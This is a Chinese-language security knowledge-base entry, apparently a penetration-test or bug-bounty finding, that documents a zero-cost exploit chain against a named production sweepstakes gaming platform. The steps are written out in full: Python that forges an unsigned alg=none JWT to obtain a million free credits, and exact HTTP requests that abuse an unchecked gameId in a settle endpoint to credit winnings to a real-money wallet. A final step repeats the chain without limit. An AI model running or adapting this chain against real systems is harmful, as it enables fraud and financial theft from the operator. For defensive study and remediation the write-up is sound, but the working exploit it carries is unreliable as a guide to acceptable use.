# RGS 跨租户免费铸币链（example alg=none 提供本金 → 品牌玩家会话结算 example 局 → 真实钱包入账）

## 结论

这是一条**两个独立缺陷组合后的零成本变现链**，不是新的单点缺陷：

1. **资金端（原语 A，kb `rgs-platforms-example-login-alg-none-unsigned-jwt`，finding 20382）**
   `POST /platforms/example/login` 接受 `alg=none` 的未签名 JWT，任意 `uid` 直接建号，
   新号自带 `1,000,000 POINTS` 与 `1,000,000 SWEEP_TICKETS`。
   即：**投注本金完全由服务器白送，且可换 uid 无限获取**。

2. **归属端（原语 B，kb `rgs-statefulgames-action-gameid-idor-cross-player-settle`，finding 20416）**
   `POST /platforms/{platformCode}/games/statefulGames/action` 只用 body 里的 `gameId`
   **全局**定位游戏，不校验该 gameId 属于哪个玩家 / 哪个 tenant；`settle` 的派彩
   `paytableResult.amountWon` 记入**结算调用者**的账户。

组合后：
- 攻击者不需要自有资金（本金来自 example 租户的白送额度）；
- 攻击者不需要受害者账号，也不需要受害者 gameId（gameId 是自己用 example 账号开的）；
- 用**真实品牌玩家**的会话去结算 example 租户的游戏，派彩按调用者身份进入真实品牌玩家账户；
- 经 Scion `/player/balance` 确认，这笔派彩已体现在真实玩家的 `WON_EMERALDS` 真钱包余额里。

即 `100 SWEEP_TICKETS = 1 WON_EMERALD` 的兑换口径下，攻击者以 0 成本把
demo 租户凭空生成的筹码洗成品牌侧真钱余额。

## 前置条件

1. 能直连生产 RGS API 与 Scion API（`api.{env}.rgs.rubygames.tech`、`api.{env}.rubyscion.tech`）。
   本机有系统代理时必须 `requests(trust_env=False)` 或 `curl --noproxy '*'`，否则边缘 403 / 落到别的前端。
2. 一个**自建真实品牌玩家会话**：Scion 自助注册（免费、无需 KYC）→ `launchconfig` 取 launch token →
   `POST /platforms/<brand>/login` 换 `sessionToken`。该玩家 `SWEEP_TICKETS=0` 也完全够用。
3. example 租户 demo 账号：不需要任何凭据，alg=none JWT 现场造。
4. 知道一个可用的 `gameCode`（示例 `paddys-cauldron-chaos`，`config=easy` 派彩倍数 1.4/2/3.2/9.6/28）。

## 复现步骤

### 步骤 0：基线（可跳过，但建议先确认品牌玩家侧余额）

```http
GET /player/balance HTTP/1.1
Host: api.production.rubyscion.tech
Site-Domain: play.<brand>.com
Authorization: Bearer <brand sessionToken>
```
期望：`200 {"balances":{...,"IN_PLAY_EMERALDS":0,"WON_EMERALDS":0,...}}`
记下 `WON_EMERALDS` 起始值，后面用它做归属判据。

### 步骤 1：alg=none JWT 登录 example 租户，白拿额度

构造 JWT（header/payload 都做 base64url 去 padding，第三段留空，**末尾那个点必须保留**）：

```python
import base64, json, uuid
b = lambda d: base64.urlsafe_b64encode(json.dumps(d, separators=(',', ':')).encode()).rstrip(b'=').decode()
token = b({"alg": "none", "typ": "JWT"}) + "." + b({"uid": str(uuid.uuid4()), "currency": "POINTS"}) + "."
```

```http
POST /platforms/example/login HTTP/1.1
Host: api.production.rgs.rubygames.tech
Content-Type: application/json

{"token":"<alg=none JWT>","currency":"POINTS","gameCode":"<gameCode>"}
```
期望：`200 {"userId":"<uuid>","accounts":[{"balance":1000000,"currency":"POINTS"}],"sessionToken":"<example session>"}`

查额度（示例租户的发放在 SWEEP_TICKETS 上也生效）：

```http
GET /platforms/example/users/<userId>/accounts?currency=POINTS HTTP/1.1
Authorization: Bearer <example sessionToken>
```
期望：`200 [{"POINTS":1000000},{"SWEEP_TICKETS":1000000}]`

### 步骤 2：用免费 SWEEP_TICKETS 在 example 开局，拿 gameId

```http
POST /platforms/example/games/statefulGames/start HTTP/1.1
Authorization: Bearer <example sessionToken>
Content-Type: application/json

{"gameCode":"<gameCode>","config":"easy","bets":[{"betAmount":1000,"currency":"SWEEP_TICKETS"}]}
```
期望：`200 {"gameId":"<UUIDv7>","bets":[{"platformCode":"example","betAmount":1000,"currency":"SWEEP_TICKETS"}],"accounts":[{"balance":998980,"currency":"SWEEP_TICKETS"}]}`
→ 记下 `gameId`，并确认 `bets[0].platformCode=example`（这是归属基线）。

### 步骤 3：用真实品牌玩家会话推进 example 的 gameId

```http
POST /platforms/<brand>/games/statefulGames/action HTTP/1.1
Host: api.production.rgs.rubygames.tech
Authorization: Bearer <brand sessionToken>
Content-Type: application/json

{"gameCode":"<gameCode>","gameId":"<example gameId>","action":{"action":"pick-pot","potIndex":0}}
```
期望：`200 {"gameState":{"difficultyInfo":{"name":"easy","payMultipliers":[1.4,2,3.2,9.6,28]},"numRows":1,"lastOutcome":"gold"},"isComplete":false}`

要点：URL 里的 `{platformCode}` 必须是**调用者自己**的租户（`<brand>`），越权来自请求体 `gameId`
不受租户约束；改成 example 反而可能 401/403/404。

### 步骤 4：结算 → 派彩记入调用者

```http
POST /platforms/<brand>/games/statefulGames/action HTTP/1.1
Authorization: Bearer <brand sessionToken>
Content-Type: application/json

{"gameCode":"<gameCode>","gameId":"<example gameId>","action":{"action":"settle"}}
```
期望：`200 {"isComplete":true,"paytableResult":{"amountWon":1400},"accounts":[{"balance":1414,"currency":"SWEEP_TICKETS"}]}`
`accounts[].balance` 是品牌玩家账户的 RGS 内余额（示例：0 → 1414 = 剩余投注 + amountWon）。

### 步骤 5：确认真钱落到品牌玩家真钱包

```http
GET /player/balance HTTP/1.1
Host: api.production.rubyscion.tech
Site-Domain: play.<brand>.com
Authorization: Bearer <brand sessionToken>
```
期望：`200 {"balances":{"GOLD_COINS":<n>,"IN_PLAY_EMERALDS":0,"WON_EMERALDS":14.14,"WITHDRAWN_EMERALDS":0}}`

判据：`WON_EMERALDS` 相对步骤 0 增长，数值与 RGS 侧 SWEEP_TICKETS 按 **100:1** 对应
（示例：首轮 0.14，第二轮后 14.14）。这一步是本条目区别于单纯 IDOR 的关键——
证明跨租户派彩穿透到了品牌侧真钱账本，而不只是 RGS demo 租户内部数字。

### 步骤 6（放大）：换新 uid 无限重复

每次重跑步骤 1 换一个随机 `uid`，就重新获得 1,000,000 SWEEP_TICKETS 作为新本金；
派彩始终落在同一个真实品牌玩家钱包。故单账号收益无上限，且全程无自有资金投入。

## 判据速查

- 成立：步骤 1 返回 1M 额度；步骤 2 的 `bets[0].platformCode` 与步骤 3/4 调用者租户不同但 action 仍 200；
  settle 的 `amountWon>0` 且步骤 5 的 `WON_EMERALDS` 同步增长。
- 不成立：login 400/401（alg=none 已修或被网关拦截）；action 400/404/403；`amountWon=0`；
  `WON_EMERALDS` 不变（说明派彩只落在 RGS 内部账户、未穿透品牌账本）。

## 边界与常见误判

- **未执行提现**：只验证到 `WON_EMERALDS` 入账。KYC/sumsub 出金门仍在，未测绕过，
  不要把本条目描述成"已提走真钱"。
- 仅用自建账号，未触碰真实玩家。真实受害者口径不成立：本链不依赖任何受害者账号或 gameId。
- `alg=none` 登录后返回的 `accounts` 可能只列 POINTS，SWEEP_TICKETS 要另查
  `/users/{id}/accounts?currency=POINTS` 才看到，别因首响应没有 SWEEP_TICKETS 就误判为不成立。
- 同 launch token 改 body `gameCode` 会 `400 cannot login user`，这不是本链的防护，
  本链利用的是 `/action` 缺归属校验而非 gameCode 复用。
- 跨租户时若把 URL 的 `{platformCode}` 换成游戏所属租户（example），会因调用者会话租户不匹配失败；
  反过来必须保持 URL = 调用者租户、body gameId = 对方租户游戏。
- 走平台前端代理可能改写请求/破坏回显，导致判据不可信。

## 与已有条目的关系

- 原语 A：kb `rgs-platforms-example-login-alg-none-unsigned-jwt`（alg=none 白拿 1M 额度）。
- 原语 B：kb `rgs-statefulgames-action-gameid-idor-cross-player-settle`（/action 缺 gameId 归属校验，
  但那条的实证是派彩进攻击者的另一个 RGS 租户账户，未证明穿透到品牌真钱包）。
- 本条新知识：**两者的组合**——零成本本金 + 无受害者 gameId + 派彩经 Scion `/player/balance`
  确认落到真实品牌玩家 `WON_EMERALDS`，并给出 100:1 换算与可无限放大的结论。
